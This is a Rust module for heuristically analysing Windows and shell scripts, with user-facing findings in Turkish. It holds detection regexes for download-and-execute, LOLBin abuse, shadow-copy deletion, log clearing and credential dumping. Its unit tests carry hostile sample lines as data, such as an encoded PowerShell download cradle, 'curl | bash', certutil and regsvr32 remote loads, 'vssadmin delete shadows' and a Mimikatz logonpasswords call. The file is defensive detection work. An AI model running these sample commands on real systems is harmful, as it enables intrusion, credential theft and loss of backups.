//! Heuristic static analysis of plain-text scripts and command files
//! (PowerShell, BAT/CMD, VBS/JS/HTA, REG and generic text scripts).
//!
//! The analyser never executes anything. All regular expressions come from the
//! linear-time `regex` crate (no backtracking) and only the first match of each
//! rule is captured, so a 2 MiB scan stays bounded. Findings are indicators for
//! the user; they are not a malicious/benign verdict.

use std::sync::LazyLock;

use base64::Engine as _;
use regex::Regex;
use serde::{Deserialize, Serialize};
use ss_core::analysis::Finding;
use ss_core::model::Severity;

/// Maximum number of bytes the script analyser inspects (decoded text bytes).
pub const MAX_SCAN_BYTES: usize = 2 * 1024 * 1024;

/// Maximum number of URLs collected in the summary.
const MAX_URLS: usize = 20;

/// Textual summary stored in `file_analysis.details_json`.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "camelCase")]
pub struct ScriptSummary {
    /// Detected text encoding (`utf-8`, `utf-8-bom`, `utf-16le`, `utf-16be`).
    pub encoding: String,
    pub bytes_scanned: usize,
    /// True when the input exceeded [`MAX_SCAN_BYTES`] and was truncated.
    pub truncated: bool,
    pub line_count: usize,
    pub longest_line_chars: usize,
    /// Unique URLs found in the scanned text (bounded).
    pub urls: Vec<String>,
    /// Number of long base64-like blobs (>= 200 characters) found.
    pub base64_blob_count: usize,
}

/// Result of a script analysis.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ScriptAnalysis {
    pub summary: ScriptSummary,
    pub findings: Vec<Finding>,
}

/// Decodes script bytes to text, detecting UTF-16/UTF-8 BOMs. Invalid sequences
/// are replaced lossily (the heuristics only depend on ASCII tokens).
pub fn decode_script_text(bytes: &[u8]) -> (String, &'static str) {
    if bytes.starts_with(&[0xFF, 0xFE]) {
        let units: Vec<u16> = bytes[2..]
            .chunks_exact(2)
            .map(|p| u16::from_le_bytes([p[0], p[1]]))
            .collect();
        let text: String = char::decode_utf16(units)
            .map(|r| r.unwrap_or('\u{FFFD}'))
            .collect();
        return (text, "utf-16le");
    }
    if bytes.starts_with(&[0xFE, 0xFF]) {
        let units: Vec<u16> = bytes[2..]
            .chunks_exact(2)
            .map(|p| u16::from_be_bytes([p[0], p[1]]))
            .collect();
        let text: String = char::decode_utf16(units)
            .map(|r| r.unwrap_or('\u{FFFD}'))
            .collect();
        return (text, "utf-16be");
    }
    if let Some(rest) = bytes.strip_prefix(&[0xEF, 0xBB, 0xBF]) {
        return (String::from_utf8_lossy(rest).into_owned(), "utf-8-bom");
    }
    (String::from_utf8_lossy(bytes).into_owned(), "utf-8")
}

// --- Compiled patterns (compiled once) -------------------------------------
macro_rules! regex {
    ($name:ident, $pattern:expr) => {
        static $name: LazyLock<Regex> =
            LazyLock::new(|| Regex::new($pattern).expect("valid regex"));
    };
}

regex!(
    PS_ENCODED,
    r"(?i)\b(?:powershell|pwsh)(?:\.exe)?\b[^\r\n]{0,240}?\s-(?:enc|encodedcommand|ec|e)\s+[A-Za-z0-9+/=]{16,}"
);
regex!(
    PS_ENCODED_B64,
    r"(?i)\s-(?:enc|encodedcommand|ec)\s+([A-Za-z0-9+/=]{16,})"
);
regex!(
    PIPE_TO_SHELL,
    r"(?i)\b(?:curl|wget|certutil|bitsadmin|iwr|irm|invoke-webrequest|invoke-restmethod|downloadstring|downloadfile)\b[^\r\n]{0,240}\|\s*(?:iex\b|invoke-expression\b|powershell\b|pwsh\b|cmd\b|bash\b|sh\b)"
);
regex!(
    LOLBIN_ABUSE,
    r"(?i)\bcertutil(?:\.exe)?\b[^\r\n]{0,120}?-(?:decode|decodehex|urlcache|split)\b|\bmshta(?:\.exe)?\s+(?:https?://|javascript:|vbscript:)|\bregsvr32(?:\.exe)?\b[^\r\n]{0,160}?(?:/i:\s*https?://|scrobj\.dll)|\brundll32(?:\.exe)?\b[^\r\n]{0,160}?javascript:|\bwmic(?:\.exe)?\s+process\s+call\s+create\b"
);
regex!(
    DOWNLOAD,
    r"(?i)\bdownloadstring\b|\bdownloadfile\b|\bdownloaddata\b|\binvoke-webrequest\b|\binvoke-restmethod\b|\bstart-bitstransfer\b|\bbitsadmin(?:\.exe)?\s+/transfer\b|\bwinhttprequest(?:\.\d+)?\b|\bxmlhttp(?:\.\d+)?\b|\b(?:iwr|irm)\s+(?:-\w+\s+)*https?://"
);
regex!(
    EXEC_POLICY_BYPASS,
    r"(?i)(?:-|/)(?:executionpolicy|ep|exec)\s+(?:bypass|unrestricted)\b"
);
regex!(
    HIDDEN_WINDOW,
    r"(?i)(?:-|/)(?:w|windowstyle)\s+hidden\b|\bstart-process\b[^\r\n]{0,160}-windowstyle\s+hidden\b"
);
regex!(
    DYNAMIC_EXEC,
    r"(?i)\binvoke-expression\b|\biex\b|\beval\s*\(|\bexecuteglobal\b|\bexecute\s*\("
);
regex!(BASE64_DECODE, r"(?i)frombase64string\b|\batob\s*\(");
regex!(
    PERSISTENCE,
    r"(?i)\bschtasks(?:\.exe)?\s+/create\b|\bsc(?:\.exe)?\s+create\b|\bnew-service\b|\breg(?:\.exe)?\s+add\b[^\r\n]*\\run(?:once)?\b|\b(?:new|set)-itemproperty\b[^\r\n]*\\run(?:once)?\b"
);
regex!(
    DEFENSE_EVASION,
    r"(?i)\bvssadmin(?:\.exe)?\s+delete\s+shadows\b|\bwmic(?:\.exe)?\s+shadowcopy\s+delete\b|\bwbadmin(?:\.exe)?\s+delete\b|\bwevtutil(?:\.exe)?\s+cl\b|\bbcdedit(?:\.exe)?\s+/set\b[^\r\n]{0,80}(?:recoveryenabled|bootstatuspolicy)|\bfsutil(?:\.exe)?\s+usn\s+deletejournal\b"
);
regex!(
    CREDENTIAL_ACCESS,
    r"(?i)\bmimikatz\b|\bprocdump(?:64)?(?:\.exe)?\b[^\r\n]{0,80}lsass|\breg(?:\.exe)?\s+save\s+(?:hklm|hk\w+:)?\s*\\(?:sam|system|security)\b|\bntdsutil\b|\bcomsvcs\.dll\b[^\r\n]{0,40}minidump|\blsass\.exe\b[^\r\n]{0,60}(?:dump|minidump|copy)"
);
regex!(
    ACTIVEX_OBJECT,
    r#"(?i)createobject\s*\(\s*["'](?:wscript\.shell|shell\.application|scripting\.filesystemobject|msxml2\.(?:xmlhttp|serverxmlhttp)(?:\.\d+)?|winhttp\.winhttprequest(?:\.\d+)?|adodb\.stream|wscript\.network)["']|\bactivexobject\s*\(\s*["']|getobject\s*\(\s*["']winmgmts:"#
);
regex!(BACKTICK_ESCAPE, r"`[^\s`]");
regex!(CHAR_CODE, r"(?i)\[char\]\s*\d+|\bchr\s*\(\s*\d+\s*\)");
regex!(BASE64_BLOB, r"[A-Za-z0-9+/]{200,}={0,2}");
regex!(
    RAW_IP_URL,
    r#"(?i)https?://\d{1,3}(?:\.\d{1,3}){3}(?::\d+)?(?:[/\s"'?#]|$)"#
);
regex!(URL, r#"(?i)https?://[^\s"'<>`\)\]\}]+"#);
regex!(
    REG_AUTORUN,
    r"(?im)^\s*\[-?(?:HKEY_(?:CURRENT_USER|LOCAL_MACHINE)|HKCU|HKLM)[^\]]*\\(?:CurrentVersion\\Run(?:Once)?|Winlogon|Policies\\Explorer\\Run|Image File Execution Options)[^\]]*\]"
);
regex!(
    DECODED_SUSPICIOUS,
    r"(?i)invoke-expression|\biex\b|downloadstring|downloadfile|webclient|start-process|windowstyle\s+hidden|executionpolicy\s+bypass|https?://|frombase64string|writeprocessmemory|virtualalloc|createremotethread|mimikatz|\bcertutil\b|invoke-webrequest|net\.webclient"
);

/// Analyses script text/bytes. `extension` is the normalised lowercase
/// extension without dot (used for format specific rules such as `.reg`).
pub fn analyze(bytes: &[u8], extension: Option<&str>) -> ScriptAnalysis {
    let (full_text, encoding) = decode_script_text(bytes);
    let truncated = full_text.len() > MAX_SCAN_BYTES;
    let text: &str = if truncated {
        let mut end = MAX_SCAN_BYTES;
        while end > 0 && !full_text.is_char_boundary(end) {
            end -= 1;
        }
        &full_text[..end]
    } else {
        &full_text
    };

    let mut findings = Vec::new();
    let mut push =
        |rule_id: &str, severity: Severity, title: &str, explanation: &str, evidence: String| {
            findings.push(
                Finding::new(rule_id, "script", severity, title, explanation)
                    .with_evidence(evidence),
            );
        };

    // --- PowerShell encoded command ---------------------------------------
    if let Some(m) = PS_ENCODED.find(text) {
        push(
            "script.powershell_encoded_command",
            Severity::High,
            "PowerShell kodlanmış komut parametresi",
            "Komut satırı PowerShell'i Base64 ile kodlanmış bir komutu çalıştırmak için çağırıyor (-EncodedCommand). Bu yöntem komutun ne yaptığını gizlemek için kullanılır.",
            line_excerpt(text, m.start(), m.end()),
        );
        if let Some(caps) = PS_ENCODED_B64.captures(m.as_str())
            && let Some(decoded) = decode_base64_lenient(&caps[1])
        {
            let decoded_text = decode_payload_text(&decoded);
            let evidence = format!(
                "çözülen komut: {}",
                truncate_chars(decoded_text.trim(), 220)
            );
            if DECODED_SUSPICIOUS.is_match(&decoded_text) {
                push(
                    "script.encoded_command_payload",
                    Severity::High,
                    "Kodlanmış komut indirme/çalıştırma içeriyor",
                    "Base64 ile kodlanmış PowerShell komutu çözüldüğünde indirme, gizli pencere veya dinamik çalıştırma gibi şüpheli ifadeler içeriyor.",
                    evidence,
                );
            } else {
                push(
                    "script.encoded_command_payload",
                    Severity::Medium,
                    "Kodlanmış PowerShell komutu çözüldü",
                    "Kodlanmış komut çözüldü; içerik şüpheli anahtar kelimeler içermiyor olsa da kodlama kullanımı başlı başına inceleme gerektirir.",
                    evidence,
                );
            }
        }
    }

    // --- Download / pipe / LOLBin -----------------------------------------
    if let Some(m) = PIPE_TO_SHELL.find(text) {
        push(
            "script.pipe_to_shell",
            Severity::High,
            "İndirilen içeriğin doğrudan kabuğa aktarılması",
            "Bir komut, ağdan indirilen veya üretilen içeriği bir yorumlayıcıya (PowerShell, cmd, bash) boru hattıyla aktarıyor. Bu klasik bir 'indir ve çalıştır' tekniğidir.",
            line_excerpt(text, m.start(), m.end()),
        );
    }
    if let Some(m) = LOLBIN_ABUSE.find(text) {
        push(
            "script.lolbin_abuse",
            Severity::High,
            "Sistem aracı kötüye kullanımı (LOLBin)",
            "Certutil, mshta, regsvr32, rundll32 veya wmic gibi imzalı Windows araçları dosya indirmek ya da kod çalıştırmak için kullanılıyor. Bu araçlar güvenilir oldukları için saldırganlar tarafından sıkça kötüye kullanılır.",
            line_excerpt(text, m.start(), m.end()),
        );
    }
    if let Some(m) = DOWNLOAD.find(text) {
        push(
            "script.download",
            Severity::Medium,
            "Ağdan içerik indirme çağrısı",
            "Script ağdan içerik indiren bir işlev çağırıyor (WebClient, Invoke-WebRequest, BITS vb.). Meşru yükleme scriptleri de bunu kullanabilir; indirilen adres ve sonraki adımlar kontrol edilmelidir.",
            line_excerpt(text, m.start(), m.end()),
        );
    }
    if let Some(m) = EXEC_POLICY_BYPASS.find(text) {
        push(
            "script.execution_policy_bypass",
            Severity::Medium,
            "PowerShell çalıştırma ilkesini atlatma",
            "Komut, PowerShell çalıştırma ilkesini (ExecutionPolicy) atlatmak için Bypass veya Unrestricted değerini kullanıyor. Bu, imzasız scriptlerin çalıştırılmasını kolaylaştırır.",
            line_excerpt(text, m.start(), m.end()),
        );
    }
    if let Some(m) = HIDDEN_WINDOW.find(text) {
        push(
            "script.hidden_window",
            Severity::Medium,
            "Gizli pencerede çalıştırma",
            "Bir işlem gizli pencere stiliyle başlatılıyor (-WindowStyle Hidden). Kullanıcının fark etmemesi için kullanılan yaygın bir tekniktir.",
            line_excerpt(text, m.start(), m.end()),
        );
    }
    if let Some(m) = DYNAMIC_EXEC.find(text) {
        push(
            "script.dynamic_execution",
            Severity::Medium,
            "Dinamik kod çalıştırma",
            "Script, metni çalışma anında kod olarak yorumlayan bir işlev kullanıyor (Invoke-Expression/iex, eval, Execute). Bu, zararlı kodun gizlenmesini ve dinamik olarak üretilmesini sağlar.",
            line_excerpt(text, m.start(), m.end()),
        );
    }
    if let Some(m) = BASE64_DECODE.find(text) {
        push(
            "script.base64_decode",
            Severity::Low,
            "Base64 çözme çağrısı",
            "Script Base64 kodlu veriyi çözüyor (FromBase64String/atob). Gizlenmiş komut veya ikili veri taşımak için kullanılabilir.",
            line_excerpt(text, m.start(), m.end()),
        );
    }

    // --- Persistence / evasion / credential access -------------------------
    if let Some(m) = PERSISTENCE.find(text) {
        push(
            "script.persistence_command",
            Severity::Medium,
            "Kalıcılık kurma komutu",
            "Script zamanlanmış görev, servis veya otomatik başlatma (Run) kaydı oluşturuyor. Bu, programın her oturum açılışında tekrar çalışmasını sağlar.",
            line_excerpt(text, m.start(), m.end()),
        );
    }
    if let Some(m) = DEFENSE_EVASION.find(text) {
        push(
            "script.defense_evasion",
            Severity::High,
            "Güvenlik kayıtlarını silme / kurtarmayı engelleme",
            "Script gölge kopyalarını, yedekleri veya olay günlüklerini siliyor ya da kurtarma ayarlarını değiştiriyor. Bu davranış fidye yazılımı ve saldırgan temizliğinde yaygındır.",
            line_excerpt(text, m.start(), m.end()),
        );
    }
    if let Some(m) = CREDENTIAL_ACCESS.find(text) {
        push(
            "script.credential_access",
            Severity::High,
            "Kimlik bilgisi toplama aracı/işlemi",
            "Script kimlik bilgisi toplamak için kullanılan araç veya yöntemlere (Mimikatz, LSASS bellek dökümü, SAM/SYSTEM kayıt defteri kovanı) işaret ediyor.",
            line_excerpt(text, m.start(), m.end()),
        );
    }

    // --- Script engine / ActiveX -------------------------------------------
    if let Some(m) = ACTIVEX_OBJECT.find(text) {
        push(
            "script.activex_object",
            Severity::Medium,
            "ActiveX/COM nesnesi oluşturma",
            "Script WScript.Shell, Shell.Application, XMLHTTP veya benzeri bir COM nesnesi oluşturuyor. Bu nesneler komut çalıştırmak veya ağ istekleri yapmak için kullanılabilir.",
            line_excerpt(text, m.start(), m.end()),
        );
    }

    // --- Obfuscation ---------------------------------------------------------
    let backticks = BACKTICK_ESCAPE.find_iter(text).take(5).count();
    if backticks >= 4 {
        let first = BACKTICK_ESCAPE.find(text).unwrap();
        push(
            "script.obfuscation_backticks",
            Severity::Low,
            "Ters tırnak kaçışlarıyla gizleme",
            "Script, komut adlarını bölmek için PowerShell ters tırnak (backtick) kaçışlarını yoğun biçimde kullanıyor. Bu, statik imza ve anahtar kelime eşleşmelerinden kaçınmak için kullanılır.",
            line_excerpt(text, first.start(), first.end()),
        );
    }
    let char_codes: Vec<_> = CHAR_CODE.find_iter(text).take(6).collect();
    if char_codes.len() >= 5 {
        let start = char_codes[0].start();
        let end = char_codes[char_codes.len() - 1].end();
        push(
            "script.obfuscation_charcodes",
            Severity::Medium,
            "Karakter kodlarıyla metin oluşturma",
            "Script komut metnini [char]/Chr kodlarından birleştirerek oluşturuyor. Bu, komutların düz metin olarak görünmesini engellemek için kullanılan yaygın bir gizleme tekniğidir.",
            line_excerpt(text, start, end),
        );
    }

    // --- Base64 blobs ---------------------------------------------------------
    let mut blob_count = 0usize;
    let mut embedded_reported = false;
    let mut long_blob_reported = false;
    for m in BASE64_BLOB.find_iter(text).take(8) {
        blob_count += 1;
        let token = m.as_str();
        if let Some(decoded) = decode_base64_lenient(token) {
            if looks_like_pe(&decoded) {
                if !embedded_reported {
                    embedded_reported = true;
                    push(
                        "script.embedded_executable",
                        Severity::High,
                        "Base64 içinde gizlenmiş çalıştırılabilir (PE)",
                        "Uzun bir Base64 bloğu çözüldüğünde PE (Windows çalıştırılabilir) başlığı ortaya çıkıyor. Script bir programı metin içine gömülü olarak taşıyor ve çalışma anında bırakıyor olabilir.",
                        format!("Base64 blok ({} karakter) → PE başlığı", token.len()),
                    );
                }
            } else if !long_blob_reported && token.len() >= 400 {
                long_blob_reported = true;
                let printable = decoded
                    .iter()
                    .filter(|b| b.is_ascii_graphic() || **b == b' ')
                    .count();
                let ratio = printable as f64 / decoded.len().max(1) as f64;
                if ratio > 0.85 {
                    let preview = String::from_utf8_lossy(&decoded[..decoded.len().min(120)]);
                    push(
                        "script.long_encoded_blob",
                        Severity::Low,
                        "Uzun Base64 bloğu",
                        "Script içinde uzun bir Base64 kodlu metin bloğu var. Gizlenmiş komut veya yapılandırma olabilir; içerik çözülerek incelenmelidir.",
                        format!(
                            "{} karakter → {}",
                            token.len(),
                            truncate_chars(&preview, 160)
                        ),
                    );
                }
            }
        }
    }

    // --- URLs -----------------------------------------------------------------
    let mut urls: Vec<String> = Vec::new();
    for m in URL.find_iter(text) {
        let url = m
            .as_str()
            .trim_end_matches(['.', ',', ';', ':', '!', '?'])
            .to_string();
        if !urls.contains(&url) && urls.len() < MAX_URLS {
            urls.push(url);
        }
        if urls.len() >= MAX_URLS {
            break;
        }
    }
    if let Some(m) = RAW_IP_URL.find(text) {
        push(
            "script.raw_ip_url",
            Severity::Medium,
            "Doğrudan IP adresine bağlantı",
            "Script alan adı yerine doğrudan bir IP adresine HTTP(S) bağlantısı kuruyor. Bu, alan adı tabanlı engellemeleri aşmak ve izini gizlemek için kullanılabilir.",
            line_excerpt(text, m.start(), m.end()),
        );
    }

    // --- .reg autorun keys ----------------------------------------------------
    if extension == Some("reg")
        && let Some(m) = REG_AUTORUN.find(text)
    {
        push(
            "script.registry_autorun",
            Severity::Medium,
            "Kayıt defteri otomatik başlatma anahtarı",
            "Kayıt defteri dosyası otomatik başlatma (Run/RunOnce/Winlogon/IFEO) anahtarlarını değiştiriyor. Bu anahtarlar her oturum açılışında program çalıştırmak için kullanılır.",
            m.as_str().trim().to_string(),
        );
    }

    // Keep deterministic order: highest severity first, then rule id.
    findings.sort_by(|a, b| {
        b.severity
            .rank()
            .cmp(&a.severity.rank())
            .then_with(|| a.rule_id.cmp(&b.rule_id))
    });

    let summary = ScriptSummary {
        encoding: encoding.to_string(),
        bytes_scanned: text.len(),
        truncated,
        line_count: text.lines().count(),
        longest_line_chars: text.lines().map(|l| l.chars().count()).max().unwrap_or(0),
        urls,
        base64_blob_count: blob_count,
    };

    ScriptAnalysis { summary, findings }
}

fn decode_base64_lenient(token: &str) -> Option<Vec<u8>> {
    let engine = base64::engine::general_purpose::STANDARD;
    if let Ok(bytes) = engine.decode(token) {
        return Some(bytes);
    }
    let trimmed = token.trim_end_matches('=');
    base64::engine::general_purpose::STANDARD_NO_PAD
        .decode(trimmed)
        .ok()
}

/// Decodes a payload that is usually UTF-16LE (PowerShell -EncodedCommand) or
/// UTF-8. Heuristic: many zero bytes on odd positions means UTF-16LE.
fn decode_payload_text(bytes: &[u8]) -> String {
    let sample = &bytes[..bytes.len().min(256)];
    let odd_zeros = sample
        .iter()
        .skip(1)
        .step_by(2)
        .filter(|b| **b == 0)
        .count();
    let pairs = sample.len() / 2;
    if pairs > 0 && odd_zeros * 2 > pairs {
        let units: Vec<u16> = bytes
            .chunks_exact(2)
            .map(|p| u16::from_le_bytes([p[0], p[1]]))
            .collect();
        return char::decode_utf16(units)
            .map(|r| r.unwrap_or('\u{FFFD}'))
            .collect();
    }
    String::from_utf8_lossy(bytes).into_owned()
}

fn looks_like_pe(bytes: &[u8]) -> bool {
    if bytes.len() < 0x40 || &bytes[..2] != b"MZ" {
        return false;
    }
    let lfanew = u32::from_le_bytes([bytes[0x3C], bytes[0x3D], bytes[0x3E], bytes[0x3F]]) as usize;
    lfanew >= 0x40
        && lfanew.saturating_add(4) <= bytes.len()
        && &bytes[lfanew..lfanew + 4] == b"PE\0\0"
}

fn truncate_chars(text: &str, max_chars: usize) -> String {
    let cleaned: String = text
        .chars()
        .map(|c| if c.is_control() { ' ' } else { c })
        .collect();
    let mut out: String = cleaned.chars().take(max_chars).collect();
    if cleaned.chars().count() > max_chars {
        out.push('…');
    }
    out
}

/// Returns the trimmed source line around `start..end`, bounded for evidence.
fn line_excerpt(text: &str, start: usize, end: usize) -> String {
    let line_start = text[..start]
        .rfind(['\n', '\r'])
        .map(|i| i + 1)
        .unwrap_or(0);
    let line_end = text[end..]
        .find(['\n', '\r'])
        .map(|i| end + i)
        .unwrap_or(text.len());
    truncate_chars(text[line_start..line_end].trim(), 240)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn rule_ids(analysis: &ScriptAnalysis) -> Vec<&str> {
        analysis
            .findings
            .iter()
            .map(|f| f.rule_id.as_str())
            .collect()
    }

    fn encode_utf16_base64(text: &str) -> String {
        let bytes: Vec<u8> = text.encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
        base64::engine::general_purpose::STANDARD.encode(bytes)
    }

    #[test]
    fn benign_script_produces_no_findings() {
        let script = b"# Merhaba\necho \"Merhaba dunya\"\ndir C:\\Temp\n";
        let analysis = analyze(script, Some("bat"));
        assert!(
            analysis.findings.is_empty(),
            "findings: {:?}",
            analysis.findings
        );
        assert_eq!(analysis.summary.line_count, 3);
        assert_eq!(analysis.summary.encoding, "utf-8");
        assert!(analysis.summary.urls.is_empty());
    }

    #[test]
    fn detects_encoded_powershell_and_decodes_payload() {
        let payload = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/p.ps1')";
        let encoded = encode_utf16_base64(payload);
        let script =
            format!("powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand {encoded}\r\n");
        let analysis = analyze(script.as_bytes(), Some("ps1"));
        let ids = rule_ids(&analysis);
        assert!(
            ids.contains(&"script.powershell_encoded_command"),
            "{ids:?}"
        );
        assert!(ids.contains(&"script.encoded_command_payload"), "{ids:?}");
        assert!(ids.contains(&"script.hidden_window"), "{ids:?}");
        let payload_finding = analysis
            .findings
            .iter()
            .find(|f| f.rule_id == "script.encoded_command_payload")
            .unwrap();
        assert_eq!(payload_finding.severity, Severity::High);
        assert!(
            payload_finding
                .evidence
                .as_deref()
                .unwrap()
                .contains("DownloadString")
        );
    }

    #[test]
    fn detects_pipe_to_shell_and_lolbins() {
        let a = analyze(b"curl -fsSL http://example.test/x.sh | bash\n", Some("sh"));
        assert!(
            rule_ids(&a).contains(&"script.pipe_to_shell"),
            "{:?}",
            rule_ids(&a)
        );

        let b = analyze(
            b"certutil -urlcache -split -f http://example.test/a.exe a.exe\n",
            Some("bat"),
        );
        assert!(
            rule_ids(&b).contains(&"script.lolbin_abuse"),
            "{:?}",
            rule_ids(&b)
        );

        let c = analyze(
            b"mshta javascript:close()\nregsvr32 /s /n /u /i:http://example.test/x.sct scrobj.dll\n",
            Some("cmd"),
        );
        assert!(rule_ids(&c).contains(&"script.lolbin_abuse"));
    }

    #[test]
    fn detects_persistence_and_defense_evasion() {
        let script = b"schtasks /create /tn Updater /tr powershell.exe /sc onlogon\nvssadmin delete shadows /all /quiet\nwevtutil cl Security\n";
        let analysis = analyze(script, Some("bat"));
        let ids = rule_ids(&analysis);
        assert!(ids.contains(&"script.persistence_command"), "{ids:?}");
        assert!(ids.contains(&"script.defense_evasion"), "{ids:?}");
    }

    #[test]
    fn detects_credentials_and_vbs_objects() {
        let script = br#"Set s = CreateObject("WScript.Shell")
s.Run "mimikatz.exe sekurlsa::logonpasswords", 0
eval("x")
"#;
        let analysis = analyze(script, Some("vbs"));
        let ids = rule_ids(&analysis);
        assert!(ids.contains(&"script.activex_object"), "{ids:?}");
        assert!(ids.contains(&"script.credential_access"), "{ids:?}");
        assert!(ids.contains(&"script.dynamic_execution"), "{ids:?}");
        assert!(!ids.contains(&"script.hidden_window"), "{ids:?}");
    }

    #[test]
    fn detects_obfuscation_and_raw_ip_urls() {
        let mut script = String::from(
            "& (\"i`e`x`p`r\" -replace '`','')\n$cmd = [char]73 + [char]69 + [char]88 + [char]40 + [char]49 + [char]41\n",
        );
        script.push_str("$u = 'http://198.51.100.9/a.ps1'\n");
        for i in 0..6 {
            script.push_str(&format!("${i} = \"a\"\n"));
        }
        let analysis = analyze(script.as_bytes(), Some("ps1"));
        let ids = rule_ids(&analysis);
        assert!(ids.contains(&"script.obfuscation_backticks"), "{ids:?}");
        assert!(ids.contains(&"script.obfuscation_charcodes"), "{ids:?}");
        assert!(ids.contains(&"script.raw_ip_url"), "{ids:?}");
        assert_eq!(analysis.summary.urls, vec!["http://198.51.100.9/a.ps1"]);
    }

    #[test]
    fn detects_embedded_pe_in_base64_blob() {
        // Minimal valid PE header + padding, base64 encoded.
        let mut pe = vec![0u8; 512];
        pe[..2].copy_from_slice(b"MZ");
        pe[0x3C..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        let blob = base64::engine::general_purpose::STANDARD.encode(&pe);
        let script = format!("$data = '{blob}'\n");
        let analysis = analyze(script.as_bytes(), Some("ps1"));
        let ids = rule_ids(&analysis);
        assert!(ids.contains(&"script.embedded_executable"), "{ids:?}");
        assert_eq!(analysis.summary.base64_blob_count, 1);
        let finding = analysis
            .findings
            .iter()
            .find(|f| f.rule_id == "script.embedded_executable")
            .unwrap();
        assert_eq!(finding.severity, Severity::High);
        // Evidence must not contain the raw base64 payload.
        assert!(!finding.evidence.as_deref().unwrap().contains(&blob[..40]));
    }

    #[test]
    fn long_base64_text_blob_is_reported_as_low() {
        let text = "Bu bir gizli nottur ve uzun bir metindir. ".repeat(12);
        let blob = base64::engine::general_purpose::STANDARD.encode(text.as_bytes());
        assert!(blob.len() >= 400);
        let analysis = analyze(format!("$x = '{blob}'").as_bytes(), Some("ps1"));
        let ids = rule_ids(&analysis);
        assert!(ids.contains(&"script.long_encoded_blob"), "{ids:?}");
        assert!(!ids.contains(&"script.embedded_executable"));
    }

    #[test]
    fn reg_autorun_only_flagged_for_reg_extension() {
        let reg = b"Windows Registry Editor Version 5.00\r\n\r\n[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\r\n\"Updater\"=\"C:\\\\Users\\\\x\\\\a.exe\"\r\n";
        let with_ext = analyze(reg, Some("reg"));
        assert!(rule_ids(&with_ext).contains(&"script.registry_autorun"));
        let no_ext = analyze(reg, Some("txt"));
        assert!(!rule_ids(&no_ext).contains(&"script.registry_autorun"));
    }

    #[test]
    fn decodes_utf16_scripts() {
        let text = "Write-Host 'merhaba'";
        let mut bytes = vec![0xFF, 0xFE];
        for unit in text.encode_utf16() {
            bytes.extend_from_slice(&unit.to_le_bytes());
        }
        let analysis = analyze(&bytes, Some("ps1"));
        assert_eq!(analysis.summary.encoding, "utf-16le");
        assert!(analysis.findings.is_empty());
    }

    #[test]
    fn truncated_input_is_bounded_and_reported() {
        let mut data = vec![b'a'; MAX_SCAN_BYTES + 1024];
        data.extend_from_slice(b" powershell -enc AAAAAAAAAAAAAAAAAAAAAAAA");
        let analysis = analyze(&data, Some("txt"));
        assert!(analysis.summary.truncated);
        assert_eq!(analysis.summary.bytes_scanned, MAX_SCAN_BYTES);
    }
}
